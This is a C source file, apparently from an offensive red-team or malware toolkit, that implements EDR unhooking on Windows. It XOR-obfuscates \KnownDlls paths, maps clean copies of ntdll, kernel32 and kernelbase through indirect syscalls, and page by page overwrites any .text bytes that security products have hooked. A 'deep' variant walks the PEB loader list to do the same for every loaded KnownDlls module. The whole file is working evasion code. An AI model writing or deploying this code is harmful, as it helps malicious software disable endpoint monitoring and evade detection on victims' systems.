#include "Unhooker.h"
#include "Common.h"
#include "ApiHashing.h"
#include "../Engine/NtApi.h"
#include "../Engine/OpsecFlags.h"
#include "Syscalls.h"

/* Local LDR view (winternl.h already defines PEB/LDR_DATA_TABLE_ENTRY;
 * Stub/Structs.h would collide). Based at InMemoryOrderLinks. */
typedef struct _UNHOOK_LDR_ENTRY {
    LIST_ENTRY InMemoryOrderLinks;
    PVOID Reserved1[2];
    PVOID DllBase;
    PVOID EntryPoint;
    PVOID Reserved3;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} UNHOOK_LDR_ENTRY, *PUNHOOK_LDR_ENTRY;

/* XOR key 0xAA — same as in Syscalls.c for consistency.
 * Encoded paths: \KnownDlls\ntdll.dll (20 bytes),
 *                \KnownDlls\kernel32.dll (23 bytes),
 *                \KnownDlls\kernelbase.dll (25 bytes). */
static const BYTE kEncNtdll[] = {
    0xF6,0xE1,0xC4,0xC5,0xDD,0xC4,0xEE,0xC6,0xC6,0xD9,
    0xF6,0xC4,0xDE,0xCE,0xC6,0xC6,0x84,0xCE,0xC6,0xC6
};
static const BYTE kEncKernel32[] = {
    0xF6,0xE1,0xC4,0xC5,0xDD,0xC4,0xEE,0xC6,0xC6,0xD9,
    0xF6,0xC1,0xCF,0xD8,0xC4,0xCF,0xC6,0x99,0x98,0x84,
    0xCE,0xC6,0xC6
};
static const BYTE kEncKernelbase[] = {
    0xF6,0xE1,0xC4,0xC5,0xDD,0xC4,0xEE,0xC6,0xC6,0xD9,
    0xF6,0xC1,0xCF,0xD8,0xC4,0xCF,0xC6,0xC8,0xCB,0xD9,
    0xCF,0x84,0xCE,0xC6,0xC6
};

/* Maps a section from \KnownDlls\ using HellsHall (clean trampoline).
 * Returns the base of the mapping or NULL on error. */
static PVOID MapKnownDllPathW(const wchar_t* wPath, int len) {
    UNICODE_STRING us;
    us.Length = (USHORT)(len * sizeof(wchar_t));
    us.MaximumLength = us.Length + sizeof(wchar_t);
    us.Buffer = wPath;

    /* OBJECT_ATTRIBUTES — same definition as in Syscalls.c (found in Structs.h/Syscalls.c).
     * Inline init, to avoid including external header. */
    OBJECT_ATTRIBUTES oa;
    oa.Length = sizeof(OBJECT_ATTRIBUTES);
    oa.RootDirectory = NULL;
    oa.ObjectName = &us;
    oa.Attributes = 0x40; /* OBJ_CASE_INSENSITIVE */
    oa.SecurityDescriptor = NULL;
    oa.SecurityQualityOfService = NULL;

    HANDLE hSection = NULL;
    NTSTATUS st = pNtOpenSection(&hSection, SECTION_MAP_READ, &oa);
    if (st < 0 || !hSection) return NULL;

    PVOID  pBase = NULL;
    SIZE_T viewSize = 0;
    st = pNtMapViewOfSection(hSection, (HANDLE)-1, &pBase,
        0, 0, NULL, &viewSize, 1 /*ViewShare*/,
        0, PAGE_READONLY);
    pNtClose(hSection);
    if (st < 0 || !pBase) return NULL;
    return pBase;
}

static PVOID MapKnownDll(const BYTE* enc, int len, BYTE xorKey) {
    wchar_t wPath[96];
    if (len <= 0 || len >= 96) return NULL;
    for (int i = 0; i < len; i++) wPath[i] = (wchar_t)(enc[i] ^ xorKey);
    wPath[len] = L'\0';
    return MapKnownDllPathW(wPath, len);
}

/* Compares page by page the .text section of the hooked vs clean module.
 * If different: NtProtect RX→RW, memcpy from clean, NtProtect back to RX.
 * Returns the number of pages actually rewritten.
 *
 * Identity guards matter for --unhook-all: a module can share a base name with
 * a KnownDlls entry but be a different build (app-local copy, servicing skew).
 * The clean view and the hooked image must agree on timestamp, SizeOfImage,
 * NumberOfSections and the .text VirtualAddress before any bytes are copied; the copy length is clamped to the
 * smaller .text size. The main image is never a target. */
static DWORD UnhookModule(PVOID hookedBase, PVOID cleanBase) {
    if (!hookedBase || !cleanBase) return 0;

    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)hookedBase;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return 0;
    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)((PBYTE)hookedBase + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) return 0;

    PIMAGE_DOS_HEADER pCDos = (PIMAGE_DOS_HEADER)cleanBase;
    if (pCDos->e_magic != IMAGE_DOS_SIGNATURE) return 0;
    PIMAGE_NT_HEADERS pCNt = (PIMAGE_NT_HEADERS)((PBYTE)cleanBase + pCDos->e_lfanew);
    if (pCNt->Signature != IMAGE_NT_SIGNATURE) return 0;

    if (pNt->FileHeader.TimeDateStamp != pCNt->FileHeader.TimeDateStamp ||
        pNt->FileHeader.NumberOfSections != pCNt->FileHeader.NumberOfSections ||
        pNt->OptionalHeader.SizeOfImage != pCNt->OptionalHeader.SizeOfImage)
        return 0;

#if defined(_M_X64)
    PPEB pPeb = (PPEB)__readgsqword(0x60);
#else
    PPEB pPeb = (PPEB)__readfsdword(0x30);
#endif
    if (pPeb && pPeb->Reserved3[1] == hookedBase) return 0;

    PIMAGE_SECTION_HEADER pHookText = NULL;
    PIMAGE_SECTION_HEADER pCleanText = NULL;
    PIMAGE_SECTION_HEADER pSec = IMAGE_FIRST_SECTION(pNt);
    for (int i = 0; i < pNt->FileHeader.NumberOfSections; i++, pSec++) {
        if (custom_memcmp((char*)pSec->Name, ".text", 5) == 0) { pHookText = pSec; break; }
    }
    pSec = IMAGE_FIRST_SECTION(pCNt);
    for (int i = 0; i < pCNt->FileHeader.NumberOfSections; i++, pSec++) {
        if (custom_memcmp((char*)pSec->Name, ".text", 5) == 0) { pCleanText = pSec; break; }
    }
    if (!pHookText || !pCleanText) return 0;
    if (pHookText->VirtualAddress != pCleanText->VirtualAddress) return 0;

    DWORD sSize = pHookText->Misc.VirtualSize;
    if (pCleanText->Misc.VirtualSize < sSize) sSize = pCleanText->Misc.VirtualSize;
    if (sSize == 0) return 0;
    if (sSize > pNt->OptionalHeader.SizeOfImage ||
        pHookText->VirtualAddress > pNt->OptionalHeader.SizeOfImage - sSize ||
        sSize > pCNt->OptionalHeader.SizeOfImage ||
        pCleanText->VirtualAddress > pCNt->OptionalHeader.SizeOfImage - sSize)
        return 0;

    PBYTE pHook = (PBYTE)hookedBase + pHookText->VirtualAddress;
    PBYTE pClean = (PBYTE)cleanBase + pCleanText->VirtualAddress;
    DWORD pages = (sSize + 0xFFF) >> 12;
    DWORD rewritten = 0;

    for (DWORD p = 0; p < pages; p++) {
        PBYTE pHPage = pHook + (SIZE_T)p * 0x1000;
        PBYTE pCPage = pClean + (SIZE_T)p * 0x1000;
        DWORD pageBytes = (p == pages - 1 && (sSize & 0xFFF))
            ? (sSize & 0xFFF) : 0x1000;

        if (custom_memcmp(pHPage, pCPage, pageBytes) == 0) continue;

        /* Page differs — EDR installed inline hook. */
        PVOID  pBase = pHPage;
        SIZE_T sz = 0x1000;
        ULONG  old = 0;
        if (pNtProtectVirtualMemory((HANDLE)-1, &pBase, &sz,
            PAGE_READWRITE, &old) < 0) continue;
        custom_memcpy(pHPage, pCPage, pageBytes);
        if (pNtProtectVirtualMemory((HANDLE)-1, &pBase, &sz,
            PAGE_EXECUTE_READ, &old) < 0)
            g_OpsecDiag |= OPSEC_DIAG_UNHOOK_RESTORE_FAIL;
        rewritten++;
    }
    return rewritten;
}

BOOL Unhook_RestoreAll(void) {
    /* Map clean copies from \KnownDlls\ */
    PVOID pCNtdll = MapKnownDll(kEncNtdll, 20, 0xAA);
    PVOID pCK32 = MapKnownDll(kEncKernel32, 23, 0xAA);
    PVOID pCKbase = MapKnownDll(kEncKernelbase, 25, 0xAA);

    /* Base addresses in process — PEB walk through GetModuleHandleH */
    PVOID pHNtdll = GetModuleHandleH(g_Hash_ntdll);
    PVOID pHK32 = GetModuleHandleH(g_Hash_kernel32);
    PVOID pHKbase = GetModuleHandleH(g_Hash_kernelbase);

    if (pCNtdll && pHNtdll) { UnhookModule(pHNtdll, pCNtdll);  pNtUnmapViewOfSection((HANDLE)-1, pCNtdll); }
    if (pCK32 && pHK32) { UnhookModule(pHK32, pCK32);    pNtUnmapViewOfSection((HANDLE)-1, pCK32); }
    if (pCKbase && pHKbase) { UnhookModule(pHKbase, pCKbase);  pNtUnmapViewOfSection((HANDLE)-1, pCKbase); }

    return TRUE;
}

/* Deep variant (--unhook-all): walk PEB LDR and restore .text for every
 * module that also exists in \KnownDlls\. The prefix is decoded from the
 * already-encoded ntdll path; no new plaintext string is introduced. */
BOOL Unhook_RestoreAllDeep(void) {
    WCHAR prefix[16];
    for (int i = 0; i < 11; i++) prefix[i] = (WCHAR)(kEncNtdll[i] ^ 0xAA);
    prefix[11] = L'\0';

#if defined(_M_X64)
    PPEB pPeb = (PPEB)__readgsqword(0x60);
#else
    PPEB pPeb = (PPEB)__readfsdword(0x30);
#endif
    if (!pPeb || !pPeb->Ldr) return FALSE;

    PLIST_ENTRY pHead = &pPeb->Ldr->InMemoryOrderModuleList;
    DWORD restored = 0;

    for (PLIST_ENTRY pCur = pHead->Flink; pCur != pHead; pCur = pCur->Flink) {
        PUNHOOK_LDR_ENTRY pEntry =
            CONTAINING_RECORD(pCur, UNHOOK_LDR_ENTRY, InMemoryOrderLinks);
        if (!pEntry->DllBase || !pEntry->BaseDllName.Buffer || pEntry->BaseDllName.Length == 0)
            continue;

        int chars = pEntry->BaseDllName.Length / (int)sizeof(WCHAR);
        if (chars <= 0 || chars > 80) continue;

        WCHAR path[96];
        int n = 0;
        while (n < 11) { path[n] = prefix[n]; n++; }
        for (int i = 0; i < chars && n < 95; i++)
            path[n++] = pEntry->BaseDllName.Buffer[i];
        path[n] = L'\0';

        PVOID pClean = MapKnownDllPathW(path, n);
        if (!pClean) continue;

        restored += UnhookModule(pEntry->DllBase, pClean);
        pNtUnmapViewOfSection((HANDLE)-1, pClean);
    }

    if (restored == 0) g_OpsecDiag |= OPSEC_DIAG_UNHOOK_DEEP_EMPTY;
    return restored > 0;
}